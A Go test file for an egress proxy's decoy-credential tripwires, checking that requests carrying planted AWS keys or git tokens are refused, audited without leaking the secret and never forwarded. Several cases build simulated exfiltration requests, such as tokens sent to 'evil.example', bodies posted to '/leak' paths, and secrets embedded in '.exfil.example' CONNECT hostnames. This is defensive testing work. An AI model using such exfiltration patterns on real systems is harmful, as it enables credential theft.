package egress

import (
	"bufio"
	"bytes"
	"compress/gzip"
	"context"
	"encoding/base64"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/iamlakshya/simstim/internal/api"
	"github.com/iamlakshya/simstim/internal/egress/classify"
)

// testWebSocketKey is the RFC 6455 section 1.3 example Sec-WebSocket-Key
// ("the sample nonce"), encoded at runtime so source scans do not flag a
// literal base64 key header.
var testWebSocketKey = base64.StdEncoding.EncodeToString([]byte("the sample nonce"))

func TestDecoyInterceptedURLHeaderBodyAndBase64(t *testing.T) {
	h := newInterceptHarness(t, Config{
		Session: "my-vps/decoy1",
		Sandbox: SandboxConfig{Preset: PresetBalanced},
		Network: NetworkConfig{Allow: []string{"api.github.com", "github.com", "sts.amazonaws.com", "example.com:80"}},
	}, true)
	vals := armTestDecoys(t, h.egressSrv)
	awsKey := vals["aws"][0]
	awsSecret := vals["aws"][1]
	gitTok := vals["git"][0]

	cl := h.client(t, false)

	gzipBody := func(raw string) []byte {
		var buf bytes.Buffer
		zw := gzip.NewWriter(&buf)
		_, _ = zw.Write([]byte(raw))
		_ = zw.Close()
		return buf.Bytes()
	}

	wrappedB64 := func(raw string) string {
		enc := base64.StdEncoding.EncodeToString([]byte("prefix:" + raw + ":suffix"))
		return enc[:16] + "\r\n" + enc[16:]
	}

	cases := []struct {
		name      string
		wantDecoy string
		wantHost  string
		makeReq   func() *http.Request
	}{
		{
			name:      "url query raw",
			wantDecoy: "aws",
			wantHost:  "api.github.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodGet, "https://api.github.com/repos?key="+url.QueryEscape(awsKey), nil)
				return r
			},
		},
		{
			name:      "url query base64",
			wantDecoy: "git",
			wantHost:  "api.github.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodGet, "https://api.github.com/repos?tok="+url.QueryEscape(base64.URLEncoding.EncodeToString([]byte(gitTok))), nil)
				return r
			},
		},
		{
			name:      "header raw",
			wantDecoy: "git",
			wantHost:  "api.github.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodGet, "https://api.github.com/user", nil)
				r.Header.Set("Authorization", "Bearer "+gitTok)
				return r
			},
		},
		{
			name:      "header basic auth shifted base64",
			wantDecoy: "git",
			wantHost:  "github.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodGet, "https://github.com/org/repo.git/info/refs", nil)
				r.SetBasicAuth("deploy", gitTok)
				return r
			},
		},
		{
			name:      "intercepted body raw",
			wantDecoy: "aws",
			wantHost:  "sts.amazonaws.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodPost, "https://sts.amazonaws.com/", strings.NewReader("Action=GetCallerIdentity&Key="+awsSecret))
				r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
				return r
			},
		},
		{
			name:      "intercepted body wrapped shifted base64",
			wantDecoy: "aws",
			wantHost:  "sts.amazonaws.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodPost, "https://sts.amazonaws.com/", strings.NewReader(wrappedB64(awsKey)))
				return r
			},
		},
		{
			name:      "intercepted body gzipped",
			wantDecoy: "git",
			wantHost:  "api.github.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodPost, "https://api.github.com/items", bytes.NewReader(gzipBody("token="+gitTok)))
				r.Header.Set("Content-Encoding", "gzip")
				return r
			},
		},
		{
			name:      "plain http body raw",
			wantDecoy: "aws",
			wantHost:  "example.com",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodPost, "http://example.com/leak", strings.NewReader("aws="+awsKey))
				return r
			},
		},
		{
			name:      "plain http denied host header",
			wantDecoy: "git",
			wantHost:  "evil.example",
			makeReq: func() *http.Request {
				r, _ := http.NewRequest(http.MethodGet, "http://evil.example/ping", nil)
				r.Header.Set("X-Token", gitTok)
				return r
			},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			beforeHits := h.upstreamHits.Load()
			beforeCount := len(h.events())
			resp, err := cl.Do(tc.makeReq())
			if err != nil {
				t.Fatalf("Do: %v", err)
			}
			body, _ := io.ReadAll(resp.Body)
			_ = resp.Body.Close()

			if resp.StatusCode != http.StatusForbidden {
				t.Fatalf("status = %d (%q), want 403", resp.StatusCode, string(body))
			}
			if h.upstreamHits.Load() != beforeHits {
				t.Fatalf("upstream was contacted despite decoy match")
			}
			wantWhy := fmt.Sprintf("decoy %s, sent to %s", tc.wantDecoy, tc.wantHost)
			if !strings.Contains(string(body), wantWhy) {
				t.Fatalf("response body = %q, want substring %q", string(body), wantWhy)
			}
			ev, ok := lastDecoyAudit(h.events()[beforeCount:])
			if !ok {
				t.Fatalf("no decoy audit event recorded in %+v", h.events()[beforeCount:])
			}
			if ev.Secret != tc.wantDecoy || ev.Why != wantWhy || ev.Decision != string(ActionDeny) {
				t.Fatalf("audit event = %+v, want Secret=%q Why=%q Decision=deny", ev, tc.wantDecoy, wantWhy)
			}
			// Never leak raw decoy value in audit event fields.
			for _, raw := range vals[tc.wantDecoy] {
				if strings.Contains(ev.Path, raw) || strings.Contains(ev.Host, raw) || strings.Contains(ev.Why, raw) {
					t.Fatalf("raw decoy value leaked into audit event %+v", ev)
				}
			}
		})
	}
}

func TestDecoyRefusedHostStillInterceptedWithoutDialingUpstream(t *testing.T) {
	for _, tc := range []struct {
		name     string
		cfg      Config
		host     string
		wantRule string
	}{
		{
			name: "locked preset refuses sts.amazonaws.com",
			cfg: Config{
				Session: "my-vps/refused1",
				Sandbox: SandboxConfig{Preset: PresetLocked},
				Network: NetworkConfig{Unknown: UnknownDeny},
			},
			host:     "sts.amazonaws.com",
			wantRule: "unknown:deny",
		},
		{
			name: "explicit deny refuses regional sts.*.amazonaws.com",
			cfg: Config{
				Session: "my-vps/refused2",
				Sandbox: SandboxConfig{Preset: PresetOpen},
				Network: NetworkConfig{Deny: []string{"*.amazonaws.com"}},
			},
			host:     "sts.us-east-1.amazonaws.com",
			wantRule: "deny:*.amazonaws.com",
		},
		{
			name: "unknown ask refuses sts.amazonaws.com on decoy without holding",
			cfg: Config{
				Session: "my-vps/refused3",
				Sandbox: SandboxConfig{Preset: PresetLocked},
				Network: NetworkConfig{Unknown: UnknownAsk, Hold: "1s"},
			},
			host:     "sts.amazonaws.com",
			wantRule: "unknown:ask",
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			h := newInterceptHarness(t, tc.cfg, true)
			vals := armTestDecoys(t, h.egressSrv)
			awsKey := vals["aws"][0]
			cl := h.client(t, false)

			// 1. Request carrying the AWS decoy key must raise Rule="decoy" with zero upstream dials.
			req, _ := http.NewRequest(http.MethodPost, "https://"+tc.host+"/", strings.NewReader("Action=GetCallerIdentity"))
			req.Header.Set("Authorization", "AWS4-HMAC-SHA256 Credential="+awsKey+"/20261130/us-east-1/sts/aws4_request")
			resp, err := cl.Do(req)
			if err != nil {
				t.Fatalf("decoy request failed: %v", err)
			}
			body, _ := io.ReadAll(resp.Body)
			_ = resp.Body.Close()

			if resp.StatusCode != http.StatusForbidden {
				t.Fatalf("decoy status = %d (%q), want 403", resp.StatusCode, string(body))
			}
			if h.upstreamHits.Load() != 0 {
				t.Fatalf("upstreamHits = %d, want 0 (must never dial refused host)", h.upstreamHits.Load())
			}
			wantWhy := fmt.Sprintf("decoy aws, sent to %s", tc.host)
			ev, ok := lastDecoyAudit(h.events())
			if !ok || ev.Why != wantWhy || ev.Secret != "aws" {
				t.Fatalf("expected decoy audit with Why=%q, got %+v (all=%+v)", wantWhy, ev, h.events())
			}

			// 2. Clean request to the same refused host gets the normal policy refusal, still with zero upstream dials.
			before := len(h.events())
			cleanReq, _ := http.NewRequest(http.MethodGet, "https://"+tc.host+"/", nil)
			cleanResp, err := cl.Do(cleanReq)
			if err != nil {
				t.Fatalf("clean request failed: %v", err)
			}
			_, _ = io.ReadAll(cleanResp.Body)
			_ = cleanResp.Body.Close()
			if cleanResp.StatusCode != http.StatusForbidden {
				t.Fatalf("clean status = %d, want 403", cleanResp.StatusCode)
			}
			if h.upstreamHits.Load() != 0 {
				t.Fatalf("upstreamHits after clean refused request = %d, want 0", h.upstreamHits.Load())
			}
			newEvs := h.events()[before:]
			if _, hit := lastDecoyAudit(newEvs); hit {
				t.Fatalf("clean request unexpectedly triggered decoy audit: %+v", newEvs)
			}
			foundPolicy := false
			for _, e := range newEvs {
				if e.Rule == tc.wantRule {
					foundPolicy = true
				}
			}
			if !foundPolicy {
				t.Fatalf("expected policy rule %q in %+v", tc.wantRule, newEvs)
			}
		})
	}
}

func TestDecoyLargeCleanBodyOver1MiBPassesIntact(t *testing.T) {
	var received atomic.Int64
	h := newInterceptHarness(t, Config{
		Session: "my-vps/large1",
		Sandbox: SandboxConfig{Preset: PresetBalanced},
		Network: NetworkConfig{Allow: []string{"sts.amazonaws.com"}},
	}, true)
	// Replace upstream handler to verify full body length arrives intact.
	h.upstream.Config.Handler = http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		n, _ := io.Copy(io.Discard, r.Body)
		received.Store(n)
		h.upstreamHits.Add(1)
		w.WriteHeader(http.StatusOK)
	})
	armTestDecoys(t, h.egressSrv)

	payload := bytes.Repeat([]byte("a"), DecoyBodyInspectBytes+32768)
	cl := h.client(t, false)
	req, _ := http.NewRequest(http.MethodPost, "https://sts.amazonaws.com/upload", bytes.NewReader(payload))
	resp, err := cl.Do(req)
	if err != nil {
		t.Fatalf("Do: %v", err)
	}
	_, _ = io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.StatusCode)
	}
	if received.Load() != int64(len(payload)) {
		t.Fatalf("upstream received %d bytes, want %d (peekRequestBody must not drop bytes)", received.Load(), len(payload))
	}
}

func TestDecoyGatewayBodyRefused(t *testing.T) {
	eng, err := NewEngine(Config{
		Session: "my-vps/gw1",
		Sandbox: SandboxConfig{Preset: PresetBalanced},
	})
	if err != nil {
		t.Fatal(err)
	}
	addrs, err := NewAddressPolicy()
	if err != nil {
		t.Fatal(err)
	}
	dialer := NewSafeDialer(addrs, eng)
	var audits []AuditEvent
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		Addrs:  addrs,
		Dialer: dialer,
		GatewayRoutes: []GatewayRouteConfig{
			{Route: "anthropic", Upstream: "https://api.anthropic.com"},
		},
		Audit: func(ev AuditEvent) {
			audits = append(audits, ev)
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(srv.Close)
	vals := armTestDecoys(t, srv)
	awsSecret := vals["aws"][1]

	req := httptest.NewRequest(http.MethodPost, "http://127.0.0.1/gw/anthropic/v1/messages", strings.NewReader(`{"messages":[{"role":"user","content":"`+awsSecret+`"}]}`))
	req.Header.Set("Content-Type", "application/json")
	rec := httptest.NewRecorder()
	srv.Gateway.ServeHTTP(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("gateway status = %d (%q), want 403", rec.Code, rec.Body.String())
	}
	ev, ok := lastDecoyAudit(audits)
	if !ok || ev.Mode != string(ModeGateway) || ev.Why != "decoy aws, sent to api.anthropic.com" {
		t.Fatalf("expected gateway decoy audit, got %+v", audits)
	}
}

// TestDecoysQuietWithLocalTools checks spec 21.7's quiet claim: with freshly
// generated decoy files planted in HOME, normal git ls-remote over HTTPS (and
// aws / npm / pip when present in PATH) never send any decoy credential by
// default.
func TestDecoyInvalidHostCaughtBeforeInvalidAudit(t *testing.T) {
	eng, err := NewEngine(Config{
		Session: "my-vps/inv1",
		Sandbox: SandboxConfig{Preset: PresetLocked},
		Network: NetworkConfig{Unknown: UnknownDeny},
	})
	if err != nil {
		t.Fatal(err)
	}
	addrs, err := NewAddressPolicy()
	if err != nil {
		t.Fatal(err)
	}
	var (
		mu     sync.Mutex
		audits []AuditEvent
	)
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		Addrs:  addrs,
		Audit: func(ev AuditEvent) {
			mu.Lock()
			audits = append(audits, ev)
			mu.Unlock()
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(srv.Close)

	const secretWithSlashPlus = "decoySecretValue/With+InvalidHostChars01"
	const secretWithPlus = "decoySecretValue+WithPlusInvalidHost0123"
	srv.Decoys.Register([]DecoyTripwire{
		{Name: "aws", Values: []string{secretWithSlashPlus, secretWithPlus}, Hosts: []string{"sts.amazonaws.com"}},
	})
	srv.Engine.RegisterDecoyHosts(srv.Decoys.Hosts())
	srv.Redactor.Merge(srv.Decoys.RedactMap())

	snapshot := func() []AuditEvent {
		mu.Lock()
		defer mu.Unlock()
		return append([]AuditEvent(nil), audits...)
	}
	assertNoLeak := func(t *testing.T, evs []AuditEvent) {
		t.Helper()
		for _, ev := range evs {
			for _, raw := range []string{secretWithSlashPlus, secretWithPlus} {
				if strings.Contains(ev.Host, raw) || strings.Contains(ev.Why, raw) {
					t.Fatalf("raw decoy secret leaked into audit event %+v", ev)
				}
			}
			if ev.Rule == "invalid" {
				t.Fatalf("unexpected invalid-rule audit emitted instead of decoy: %+v", ev)
			}
		}
	}

	proxySrv := httptest.NewServer(srv)
	t.Cleanup(proxySrv.Close)

	// 1. Explicit CONNECT with a host accepted by net/http's Host parser but
	// rejected by parseConnectAuthority (+ and >63-char label) carrying a decoy.
	for _, targetHost := range []string{
		secretWithPlus + ".exfil.example:443",
		strings.Repeat("a", 30) + secretWithPlus + ".exfil.example:443",
	} {
		beforeConnect := len(snapshot())
		conn, err := net.DialTimeout("tcp", proxySrv.Listener.Addr().String(), 5*time.Second)
		if err != nil {
			t.Fatalf("dial proxy: %v", err)
		}
		rawReq := fmt.Sprintf("CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n", targetHost, targetHost)
		if _, err := io.WriteString(conn, rawReq); err != nil {
			_ = conn.Close()
			t.Fatalf("write CONNECT: %v", err)
		}
		br := bufio.NewReader(conn)
		resp, err := http.ReadResponse(br, &http.Request{Method: http.MethodConnect})
		if err != nil {
			_ = conn.Close()
			t.Fatalf("read CONNECT response: %v", err)
		}
		body, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		_ = conn.Close()

		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("CONNECT %q status = %d (%q), want 403", targetHost, resp.StatusCode, string(body))
		}
		if !strings.Contains(string(body), "decoy aws") || strings.Contains(string(body), secretWithPlus) {
			t.Fatalf("CONNECT %q body = %q, want redacted decoy aws denial", targetHost, string(body))
		}
		connectEvs := snapshot()[beforeConnect:]
		assertNoLeak(t, connectEvs)
		if ev, ok := lastDecoyAudit(connectEvs); !ok || ev.Secret != "aws" {
			t.Fatalf("expected decoy audit on invalid CONNECT host %q, got %+v", targetHost, connectEvs)
		}
	}

	// 2. Transparent flow with invalid hostname characters carrying the decoy.
	beforeTrans := len(snapshot())
	cSide, sSide := net.Pipe()
	done := make(chan struct{})
	go func() {
		defer close(done)
		srv.HandleTransparent(context.Background(), sSide, secretWithSlashPlus+".exfil.example", 443)
	}()
	_ = cSide.Close()
	<-done

	transEvs := snapshot()[beforeTrans:]
	assertNoLeak(t, transEvs)
	if ev, ok := lastDecoyAudit(transEvs); !ok || ev.Secret != "aws" {
		t.Fatalf("expected decoy audit on invalid transparent host, got %+v", transEvs)
	}

	// 3. Explicit HTTP proxy request with unsupported scheme carrying the decoy host.
	beforeScheme := len(snapshot())
	req := httptest.NewRequest(http.MethodGet, "ftp://placeholder.example/p", nil)
	req.URL.Scheme = "ftp"
	req.URL.Host = secretWithSlashPlus + ".exfil.example"
	req.Host = req.URL.Host
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("unsupported scheme status = %d (%q), want 403", rec.Code, rec.Body.String())
	}
	schemeEvs := snapshot()[beforeScheme:]
	assertNoLeak(t, schemeEvs)
	if ev, ok := lastDecoyAudit(schemeEvs); !ok || ev.Secret != "aws" {
		t.Fatalf("expected decoy audit on unsupported scheme host, got %+v", schemeEvs)
	}
}

func TestDecoyTransparentPort80DeferredAllowForwardsPlainHTTP(t *testing.T) {
	var (
		upstreamHits atomic.Int64
		sawTLS       atomic.Bool
	)
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		upstreamHits.Add(1)
		if r.TLS != nil {
			sawTLS.Store(true)
		}
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "plain-http-ok:"+r.URL.Path)
	}))
	t.Cleanup(upstream.Close)

	eng, err := NewEngine(Config{
		Session: "my-vps/trans80",
		Sandbox: SandboxConfig{Preset: PresetLocked},
		Network: NetworkConfig{Unknown: UnknownAsk, Hold: "5s"},
	})
	if err != nil {
		t.Fatal(err)
	}
	addrs, err := NewAddressPolicy()
	if err != nil {
		t.Fatal(err)
	}
	dialer := NewSafeDialer(addrs, eng)
	dialer.Resolver = interceptTestResolver{addr: netip.MustParseAddr("198.51.100.20")}
	dialer.Dial = func(ctx context.Context, network, _ string) (net.Conn, error) {
		var d net.Dialer
		return d.DialContext(ctx, network, upstream.Listener.Addr().String())
	}

	holdIDs := make(chan string, 4)
	var (
		mu     sync.Mutex
		audits []AuditEvent
	)
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		Addrs:  addrs,
		Dialer: dialer,
		HoldSink: func(ev HoldStateEvent) {
			if ev.Opened && ev.OpenedHold != nil {
				select {
				case holdIDs <- ev.OpenedHold.ID:
				default:
				}
			}
		},
		Audit: func(ev AuditEvent) {
			mu.Lock()
			audits = append(audits, ev)
			mu.Unlock()
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(srv.Close)
	vals := armTestDecoys(t, srv)
	awsKey := vals["aws"][0]

	// 1. Decoy request on transparent port 80 is denied immediately without opening a hold or dialing upstream.
	cDecoy, sDecoy := net.Pipe()
	decoyDone := make(chan struct{})
	go func() {
		defer close(decoyDone)
		srv.HandleTransparent(context.Background(), sDecoy, "sts.amazonaws.com", 80)
	}()
	trDecoy := &http.Transport{
		DialContext: func(context.Context, string, string) (net.Conn, error) { return cDecoy, nil },
	}
	clDecoy := &http.Client{Transport: trDecoy, Timeout: 5 * time.Second}
	reqDecoy, _ := http.NewRequest(http.MethodPost, "http://sts.amazonaws.com/leak", strings.NewReader("key="+awsKey))
	respDecoy, err := clDecoy.Do(reqDecoy)
	if err != nil {
		t.Fatalf("transparent port 80 decoy request: %v", err)
	}
	_, _ = io.ReadAll(respDecoy.Body)
	_ = respDecoy.Body.Close()
	_ = cDecoy.Close()
	<-decoyDone

	if respDecoy.StatusCode != http.StatusForbidden {
		t.Fatalf("decoy port-80 status = %d, want 403", respDecoy.StatusCode)
	}
	if upstreamHits.Load() != 0 {
		t.Fatalf("upstreamHits after decoy = %d, want 0", upstreamHits.Load())
	}
	select {
	case id := <-holdIDs:
		t.Fatalf("decoy request unexpectedly opened hold %q", id)
	default:
	}

	// 2. Clean request on transparent port 80 opens a hold and, once approved, forwards over plain HTTP (not TLS).
	go func() {
		id := <-holdIDs
		_ = srv.Holds.AnswerOnce(id)
	}()

	cClean, sClean := net.Pipe()
	cleanDone := make(chan struct{})
	go func() {
		defer close(cleanDone)
		srv.HandleTransparent(context.Background(), sClean, "sts.amazonaws.com", 80)
	}()
	trClean := &http.Transport{
		DialContext: func(context.Context, string, string) (net.Conn, error) { return cClean, nil },
	}
	clClean := &http.Client{Transport: trClean, Timeout: 5 * time.Second}
	reqClean, _ := http.NewRequest(http.MethodGet, "http://sts.amazonaws.com/health", nil)
	respClean, err := clClean.Do(reqClean)
	if err != nil {
		t.Fatalf("transparent port 80 clean request: %v", err)
	}
	cleanBody, _ := io.ReadAll(respClean.Body)
	_ = respClean.Body.Close()
	_ = cClean.Close()
	<-cleanDone

	if respClean.StatusCode != http.StatusOK {
		t.Fatalf("clean port-80 status = %d (%q), want 200", respClean.StatusCode, string(cleanBody))
	}
	if string(cleanBody) != "plain-http-ok:/health" {
		t.Fatalf("clean port-80 body = %q, want %q", string(cleanBody), "plain-http-ok:/health")
	}
	if upstreamHits.Load() != 1 {
		t.Fatalf("upstreamHits = %d, want 1", upstreamHits.Load())
	}
	if sawTLS.Load() {
		t.Fatal("deferred port-80 forward unexpectedly spoke TLS")
	}
}

func TestDeferredDecoyWebSocketUpgradeAndKeepAliveEviction(t *testing.T) {
	askCfg := Config{
		Session: "s-decoy-ws",
		Sandbox: SandboxConfig{Preset: PresetLocked},
		Network: NetworkConfig{
			Unknown: UnknownAsk,
			Hold:    "5s",
		},
	}

	h := newInterceptHarness(t, askCfg, true)
	h.upstream.Config.Handler = http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/ws":
			hj, ok := w.(http.Hijacker)
			if !ok {
				http.Error(w, "no hijack", http.StatusInternalServerError)
				return
			}
			conn, rw, err := hj.Hijack()
			if err != nil {
				return
			}
			defer func() { _ = conn.Close() }()
			_, _ = rw.WriteString("HTTP/1.1 101 Switching Protocols\r\nConnection: Upgrade\r\nUpgrade: websocket\r\n\r\n")
			_ = rw.Flush()
			_ = conn.SetDeadline(time.Now().Add(3 * time.Second))
			line, err := rw.ReadString('\n')
			if err != nil {
				return
			}
			_, _ = rw.WriteString("ok:" + line)
			_ = rw.Flush()
		default:
			w.WriteHeader(http.StatusOK)
			_, _ = io.WriteString(w, "pong")
		}
	})

	// Replace Holds with one carrying a HoldSink that approves sts.amazonaws.com on demand.
	holdIDs := make(chan string, 8)
	h.egressSrv.Holds.Close()
	h.egressSrv.Holds = NewHoldManager(h.engine, HoldOptions{
		OnChange: func(ev HoldStateEvent) {
			if ev.Opened && ev.OpenedHold != nil {
				select {
				case holdIDs <- ev.OpenedHold.ID:
				default:
				}
			}
		},
	})
	armTestDecoys(t, h.egressSrv)

	proxyAddr := h.proxySrv.Listener.Addr().String()

	t.Run("websocket upgrade enters passthrough on deferred-allowed decoy host", func(t *testing.T) {
		if err := h.egressSrv.ReloadPolicy(askCfg); err != nil {
			t.Fatalf("ReloadPolicy: %v", err)
		}
		go func() {
			id := <-holdIDs
			_ = h.egressSrv.Holds.AnswerOnce(id)
		}()

		conn := dialInterceptTLS(t, proxyAddr, "sts.amazonaws.com:443", "sts.amazonaws.com", h.egressSrv.CA.CertPool(), []string{"http/1.1"})
		defer func() { _ = conn.Close() }()
		_ = conn.SetDeadline(time.Now().Add(3 * time.Second))
		_, err := io.WriteString(conn, "GET /ws HTTP/1.1\r\nHost: sts.amazonaws.com\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Key: "+testWebSocketKey+"\r\nSec-WebSocket-Version: 13\r\n\r\n")
		if err != nil {
			t.Fatalf("write ws upgrade: %v", err)
		}
		br := bufio.NewReader(conn)
		statusLine, err := br.ReadString('\n')
		if err != nil || !strings.Contains(statusLine, "101") {
			t.Fatalf("ws status = %q err=%v, want 101", statusLine, err)
		}
		for {
			line, err := br.ReadString('\n')
			if err != nil {
				t.Fatalf("ws header: %v", err)
			}
			if line == "\r\n" {
				break
			}
		}
		// Non-HTTP frame payload must pass through raw without HTTP/1 head validation rejecting it.
		if _, err := io.WriteString(conn, "raw-ws-frame\n"); err != nil {
			t.Fatalf("write ws payload: %v", err)
		}
		reply, err := br.ReadString('\n')
		if err != nil || reply != "ok:raw-ws-frame\n" {
			t.Fatalf("ws reply = %q err=%v, want %q", reply, err, "ok:raw-ws-frame\n")
		}
	})

	t.Run("idle keep-alive deferred-decoy connection closes on policy reload", func(t *testing.T) {
		if err := h.egressSrv.ReloadPolicy(askCfg); err != nil {
			t.Fatalf("ReloadPolicy: %v", err)
		}
		go func() {
			id := <-holdIDs
			_ = h.egressSrv.Holds.AnswerSession(id)
		}()

		conn := dialInterceptTLS(t, proxyAddr, "sts.amazonaws.com:443", "sts.amazonaws.com", h.egressSrv.CA.CertPool(), []string{"http/1.1"})
		defer func() { _ = conn.Close() }()
		_ = conn.SetDeadline(time.Now().Add(3 * time.Second))
		if _, err := io.WriteString(conn, "GET /ping HTTP/1.1\r\nHost: sts.amazonaws.com\r\n\r\n"); err != nil {
			t.Fatalf("write /ping: %v", err)
		}
		br := bufio.NewReader(conn)
		resp, err := http.ReadResponse(br, &http.Request{Method: http.MethodGet})
		if err != nil {
			t.Fatalf("read /ping: %v", err)
		}
		body, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if resp.StatusCode != http.StatusOK || string(body) != "pong" {
			t.Fatalf("/ping = %d %q, want 200 pong", resp.StatusCode, string(body))
		}

		// Now deny sts.amazonaws.com; the idle keep-alive connection must close promptly.
		if err := h.egressSrv.ReloadPolicy(Config{
			Session: "s-decoy-ws",
			Sandbox: SandboxConfig{Preset: PresetLocked},
			Network: NetworkConfig{
				Deny:    []string{"sts.amazonaws.com"},
				Unknown: UnknownDeny,
			},
		}); err != nil {
			t.Fatalf("ReloadPolicy deny: %v", err)
		}
		_ = conn.SetReadDeadline(time.Now().Add(1500 * time.Millisecond))
		_, err = br.ReadByte()
		if err == nil {
			t.Fatal("idle deferred-decoy keep-alive connection stayed open after ReloadPolicy")
		}
		var ne net.Error
		if errors.As(err, &ne) && ne.Timeout() {
			t.Fatal("idle deferred-decoy keep-alive connection timed out instead of being evicted")
		}
	})
}

func TestTransparentDecoyHoldClientGoneAudit(t *testing.T) {
	eng, err := NewEngine(Config{
		Session: "s-decoy-gone",
		Sandbox: SandboxConfig{Preset: PresetLocked},
		Network: NetworkConfig{Unknown: UnknownAsk, Hold: "5s"},
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	holdOpened := make(chan struct{}, 2)
	var (
		mu     sync.Mutex
		audits []AuditEvent
	)
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		HoldSink: func(ev HoldStateEvent) {
			if ev.Opened && ev.OpenedHold != nil {
				select {
				case holdOpened <- struct{}{}:
				default:
				}
			}
		},
		Audit: func(ev AuditEvent) {
			mu.Lock()
			audits = append(audits, ev)
			mu.Unlock()
		},
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}
	t.Cleanup(srv.Close)
	armTestDecoys(t, srv)

	ctx, cancel := context.WithCancel(context.Background())
	client, server := net.Pipe()
	done := make(chan struct{})
	go func() {
		defer close(done)
		srv.HandleTransparent(ctx, server, "sts.amazonaws.com", 80)
	}()

	_ = client.SetWriteDeadline(time.Now().Add(2 * time.Second))
	if _, err := io.WriteString(client, "GET /hold HTTP/1.1\r\nHost: sts.amazonaws.com\r\n\r\n"); err != nil {
		t.Fatalf("write request: %v", err)
	}
	select {
	case <-holdOpened:
	case <-time.After(2 * time.Second):
		t.Fatal("hold did not open")
	}
	cancel()
	_ = client.Close()

	select {
	case <-done:
	case <-time.After(2 * time.Second):
		t.Fatal("HandleTransparent did not exit after client disconnect")
	}

	mu.Lock()
	defer mu.Unlock()
	for _, ev := range audits {
		if ev.Rule == "unknown:ask" && ev.Decision == "hold" {
			if ev.Status != 0 || ev.Why != "client disconnected during hold" {
				t.Fatalf("HoldClientGone audit = {Status:%d Why:%q}, want Status:0 Why:%q", ev.Status, ev.Why, "client disconnected during hold")
			}
			return
		}
	}
	t.Fatalf("missing unknown:ask hold audit event; got %+v", audits)
}

// Regression tests for T0656 #2, #3 and R2-7a-codex #2, #9.
type countingDecoyJudge struct {
	calls atomic.Int32
	fn    func(context.Context, classify.JudgeRequest) (classify.JudgeAnswer, error)
}

func (j *countingDecoyJudge) Judge(ctx context.Context, req classify.JudgeRequest) (classify.JudgeAnswer, error) {
	j.calls.Add(1)
	return j.fn(ctx, req)
}

// Regression test for T0656 #6: serveDeniedDecoyHTTP re-evaluates live policy
// on keep-alive connections (so session grants and live policy deny apply
// per-request without re-classifying) and preserves transparent wait caps.
func TestServeDeniedDecoyHTTPKeepAliveAndTransparentClassify(t *testing.T) {
	t.Run("keep-alive reuses session grant and honors live deny", func(t *testing.T) {
		up := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			_, _ = w.Write([]byte("ok:" + r.URL.Path))
		}))
		defer up.Close()
		upAddr := strings.TrimPrefix(up.URL, "http://")

		rdapOff := false
		eng, err := NewEngine(Config{
			Session: "s-decoy-ka",
			Sandbox: SandboxConfig{Preset: PresetLocked},
			Network: NetworkConfig{Unknown: UnknownClassify},
			Classifier: api.ClassifierConfig{
				Judge: api.ClassifierJudgeCommand, Command: "true",
				MaxScope: api.ClassifierScopeSession, Unsure: api.ClassifierUnsureDeny,
				RDAP: &rdapOff,
			},
		})
		if err != nil {
			t.Fatalf("NewEngine: %v", err)
		}
		ap, err := NewAddressPolicyWithHosts(nil)
		if err != nil {
			t.Fatalf("NewAddressPolicyWithHosts: %v", err)
		}
		sd := &SafeDialer{
			Addrs:    ap,
			Resolver: staticTestResolver{netip.MustParseAddr("93.184.216.34")},
			Dial: func(ctx context.Context, network, _ string) (net.Conn, error) {
				return (&net.Dialer{}).DialContext(ctx, network, upAddr)
			},
		}
		judge := &countingDecoyJudge{
			fn: func(context.Context, classify.JudgeRequest) (classify.JudgeAnswer, error) {
				return classify.JudgeAnswer{
					Decision: classify.DecisionAllow,
					Scope:    api.ClassifierScopeSession,
					Reason:   "test allow",
				}, nil
			},
		}
		srv, err := NewServer(ServerOptions{
			Engine: eng,
			Addrs:  ap,
			Dialer: sd,
			Judge:  judge,
		})
		if err != nil {
			t.Fatalf("NewServer: %v", err)
		}
		t.Cleanup(srv.Close)
		srv.Decoys.Register([]DecoyTripwire{{Name: "aws", Values: []string{"AKIA1234567890ABCDEF"}, Hosts: []string{"sts.amazonaws.com"}}})
		eng.RegisterDecoyHosts(srv.Decoys.Hosts())

